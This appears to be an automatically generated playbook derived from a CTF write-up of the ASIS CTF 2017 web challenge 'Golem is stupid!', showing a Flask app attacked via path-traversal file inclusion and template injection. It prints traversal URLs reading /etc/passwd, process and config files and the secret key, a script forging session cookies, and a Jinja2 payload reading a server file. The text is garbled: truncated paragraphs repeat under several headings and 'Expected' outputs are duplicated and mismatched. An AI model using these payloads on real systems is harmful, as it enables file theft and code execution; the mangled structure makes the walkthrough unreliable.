# Golem is stupid!", Web 41pts

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8A118F50E7C41D0D`
> Repository: bl4de/ctf
> Original path: 2017/ASIS_CTF_2017/Golem/Golem_Web_writeup.md
> Source: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2017/ASIS_CTF_2017/Golem/Golem_Web_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** 2017
**Difficulty:** 

## Description

That was a really interesting challenge where exploitation of LFI (Local File Inclusion) leads to SSTI (Server Side Template Injection) in Flask web application. Here's my step-by-step writeup - how I get the flag.

## Concept

That was a really interesting challenge where exploitation of LFI (Local File Inclusion) leads to SSTI (Server Side Template Injection) in Flask web application. Here's my step-by-step writeup - how I get the flag.

## Objective

Reproduce the documented solution for Golem is stupid!", Web 41pts and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- First recon
- Exploiting LFI to get application source code
- Exploiting LFI to get application source code (command 2)
- Exploiting LFI to get application source code (command 3)

## Tools

python, file

## Phases

### recon: First recon

When we get to the provided URL https://golem.asisctf.com/ only thing we could see was simple form with one text input: After we filled it with our username, we were moved into the next, personalized "welcome screen" (also a cookie named session was set at this moment): After clicking the link, we were presented an article about Golem: That was pretty all. The first thing which was worth to take a look at was an url, which looks like a good point to check against LFI (Local File Include). After

Documented artifact:
https://golem.asisctf.com/article?name=../../../etc/passwd

### exploitation: Exploiting LFI to get application source code

There are some interesting things we can do on Linux machine with LFI like this. We can try several steps: obviouos ones like read /etc/passwd, try to read server logs from /var/log, web server configuration from /etc/apache2, files from /etc, /home, or /proc directories and so on. You can find many more stuff like this in this brilliant post by @g0tmi1k (https://twitter.com/g0tmi1k): http://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/ So I've started from read /proc/self/cmdline f

Documented artifact:
https://golem.asisctf.com/article?name=../../../proc/self/cmdline

**Expected:** Article Content: /usr/bin/uwsgi--ini/usr/share/uwsgi/conf/default.ini--ini/etc/uwsgi/apps-enabled/golem_proj.ini--daemonize/var/log/uwsgi/app/golem_proj.log
...
import os

from flask import (
    Flask,
    render_template,
    request,
    url_for,
    redirect,
    session,
    render_template_string
)
from flask.ext.session import Session

app = Flask(__name__)

execfile('flag.py')
execfile('key.py')

FLAG = flag
app.secret_key = key

@app.route("/golem", methods=["GET", "POST"])
def golem():
    if request.method != "POST":
        return redirect(url_for("index"))

    golem = request.form.get("golem") or None

    if golem is not None:
        golem = golem.replace(".", "").replace(
            "_", "").replace("{", "").replace("}", "")

    if "golem" not in session or session['golem'] is None:
        session['golem'] = golem

    template = None

    if session['golem'] is not None:
        template = '''{% % extends "layout.html" % %}
		{% % block body % %}
		 Golem Name 
		
		
		Hello: % s, why you don't look at our  a

### exploitation: Exploiting LFI to get application source code (command 2)

There are some interesting things we can do on Linux machine with LFI like this. We can try several steps: obviouos ones like read /etc/passwd, try to read server logs from /var/log, web server configuration from /etc/apache2, files from /etc, /home, or /proc directories and so on. You can find many more stuff like this in this brilliant post by @g0tmi1k (https://twitter.com/g0tmi1k): http://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/ So I've started from read /proc/self/cmdline f

Documented artifact:
https://golem.asisctf.com/article?name=../../../etc/uwsgi/apps-enabled/golem_proj.ini

**Expected:** Article Content: /usr/bin/uwsgi--ini/usr/share/uwsgi/conf/default.ini--ini/etc/uwsgi/apps-enabled/golem_proj.ini--daemonize/var/log/uwsgi/app/golem_proj.log
...
import os

from flask import (
    Flask,
    render_template,
    request,
    url_for,
    redirect,
    session,
    render_template_string
)
from flask.ext.session import Session

app = Flask(__name__)

execfile('flag.py')
execfile('key.py')

FLAG = flag
app.secret_key = key

@app.route("/golem", methods=["GET", "POST"])
def golem():
    if request.method != "POST":
        return redirect(url_for("index"))

    golem = request.form.get("golem") or None

    if golem is not None:
        golem = golem.replace(".", "").replace(
            "_", "").replace("{", "").replace("}", "")

    if "golem" not in session or session['golem'] is None:
        session['golem'] = golem

    template = None

    if session['golem'] is not None:
        template = '''{% % extends "layout.html" % %}
		{% % block body % %}
		 Golem Name 
		
		
		Hello: % s, why you don't look at our  a

### exploitation: Exploiting LFI to get application source code (command 3)

There are some interesting things we can do on Linux machine with LFI like this. We can try several steps: obviouos ones like read /etc/passwd, try to read server logs from /var/log, web server configuration from /etc/apache2, files from /etc, /home, or /proc directories and so on. You can find many more stuff like this in this brilliant post by @g0tmi1k (https://twitter.com/g0tmi1k): http://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/ So I've started from read /proc/self/cmdline f

Documented artifact:
Article Content: [uwsgi] socket	= 127.0.0.1:9090 
plugin	= python 
wsgi-file	= /opt/serverPython/golem/server.py 
chdir = /opt/serverPython/golem 
process	= 3 
callable	= app

**Expected:** Article Content: /usr/bin/uwsgi--ini/usr/share/uwsgi/conf/default.ini--ini/etc/uwsgi/apps-enabled/golem_proj.ini--daemonize/var/log/uwsgi/app/golem_proj.log
...
import os

from flask import (
    Flask,
    render_template,
    request,
    url_for,
    redirect,
    session,
    render_template_string
)
from flask.ext.session import Session

app = Flask(__name__)

execfile('flag.py')
execfile('key.py')

FLAG = flag
app.secret_key = key

@app.route("/golem", methods=["GET", "POST"])
def golem():
    if request.method != "POST":
        return redirect(url_for("index"))

    golem = request.form.get("golem") or None

    if golem is not None:
        golem = golem.replace(".", "").replace(
            "_", "").replace("{", "").replace("}", "")

    if "golem" not in session or session['golem'] is None:
        session['golem'] = golem

    template = None

    if session['golem'] is not None:
        template = '''{% % extends "layout.html" % %}
		{% % block body % %}
		 Golem Name 
		
		
		Hello: % s, why you don't look at our  a

### exploitation: Digging into server.py source code

First thing we can spot are two files executed at the beginning: Obviously, trying to read flag.py with LFI failed due to condition which can be found in the code: Great. So LFI on flag.py was not the challenge expected solution. We had to try harder :) Anyway, we can read content of key.py: That returns interesting string, which is assigned to app.secret_key in the code: (_Spoiler: No, this is not the flag either, even if it looks like one_ ;) ) What this string is used for, you can read in Fla

```python
execfile('flag.py')
execfile('key.py')

FLAG = flag
app.secret_key = key
```

**Expected:** if session['golem'] is not None:
        template = '''{% % extends "layout.html" % %}
		{% % block body % %}
		 Golem Name 
		
		
		Hello: % s, why you don't look at our  article ?
		
		
		{% % endblock % %}
		''' % session['golem']

        print

        session['golem'] = None

    return render_template_string(template)

### exploitation: Digging into server.py source code (command 2)

First thing we can spot are two files executed at the beginning: Obviously, trying to read flag.py with LFI failed due to condition which can be found in the code: Great. So LFI on flag.py was not the challenge expected solution. We had to try harder :) Anyway, we can read content of key.py: That returns interesting string, which is assigned to app.secret_key in the code: (_Spoiler: No, this is not the flag either, even if it looks like one_ ;) ) What this string is used for, you can read in Fla

```python
if 'name' in request.args:
        page = request.args.get('name')
    else:
        page = 'article'

    if page.find('flag') >= 0:
        page = 'notallowed.txt'
```

**Expected:** if session['golem'] is not None:
        template = '''{% % extends "layout.html" % %}
		{% % block body % %}
		 Golem Name 
		
		
		Hello: % s, why you don't look at our  article ?
		
		
		{% % endblock % %}
		''' % session['golem']

        print

        session['golem'] = None

    return render_template_string(template)

### exploitation: Digging into server.py source code (command 3)

First thing we can spot are two files executed at the beginning: Obviously, trying to read flag.py with LFI failed due to condition which can be found in the code: Great. So LFI on flag.py was not the challenge expected solution. We had to try harder :) Anyway, we can read content of key.py: That returns interesting string, which is assigned to app.secret_key in the code: (_Spoiler: No, this is not the flag either, even if it looks like one_ ;) ) What this string is used for, you can read in Fla

Documented artifact:
https://golem.asisctf.com/article?name=../../../opt/serverPython/golem/key.py

**Expected:** if session['golem'] is not None:
        template = '''{% % extends "layout.html" % %}
		{% % block body % %}
		 Golem Name 
		
		
		Hello: % s, why you don't look at our  article ?
		
		
		{% % endblock % %}
		''' % session['golem']

        print

        session['golem'] = None

    return render_template_string(template)

### analysis: Building SSTI payload

To be able to generate session cookie with hijacked session key, I've prepared very simple Flask application: This simple script just outputs in console ready to use session cookie, which value is our payload. Following the second part on @nVisium blog (https://nvisium.com/blog/2016/03/11/exploring-ssti-in-flask-jinja2-part-ii/) I've prepared payload which simply prints the content of flag.py file: Running script locally gave me session cookie string I could copy and paste as session cookie in G

```python
from flask import (
    Flask,
    session)
from flask.ext.session import Session

app = Flask(__name__)
app.secret_key = "7h15_5h0uld_b3_r34lly_53cur3d"

@app.route('/')
def hello_world():
    session["golem"] = "[HERE GOES OUR PAYLOAD]" 

    print session
    return session["golem"]
```

**Expected:** outputs in console ready to use session cookie, which value is our payload.

### analysis: Building SSTI payload (command 2)

To be able to generate session cookie with hijacked session key, I've prepared very simple Flask application: This simple script just outputs in console ready to use session cookie, which value is our payload. Following the second part on @nVisium blog (https://nvisium.com/blog/2016/03/11/exploring-ssti-in-flask-jinja2-part-ii/) I've prepared payload which simply prints the content of flag.py file: Running script locally gave me session cookie string I could copy and paste as session cookie in G

```python
"{{''.__class__.__mro__[2].__subclasses__()[40]('flag.py').read()}}"
```

**Expected:** outputs in console ready to use session cookie, which value is our payload.

### analysis: Building SSTI payload (command 3)

To be able to generate session cookie with hijacked session key, I've prepared very simple Flask application: This simple script just outputs in console ready to use session cookie, which value is our payload. Following the second part on @nVisium blog (https://nvisium.com/blog/2016/03/11/exploring-ssti-in-flask-jinja2-part-ii/) I've prepared payload which simply prints the content of flag.py file: Running script locally gave me session cookie string I could copy and paste as session cookie in G

Documented artifact:
Hello : flag = '<REDACTED_FLAG>' , why you don't look at our article?

**Expected:** outputs in console ready to use session cookie, which value is our payload.

## Source

- Repository: `bl4de/ctf`
- Path: `2017/ASIS_CTF_2017/Golem/Golem_Web_writeup.md`
- Commit: `7e48b1a697a898ac7a1e6856a91041afa529a8be`
- URL: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2017/ASIS_CTF_2017/Golem/Golem_Web_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
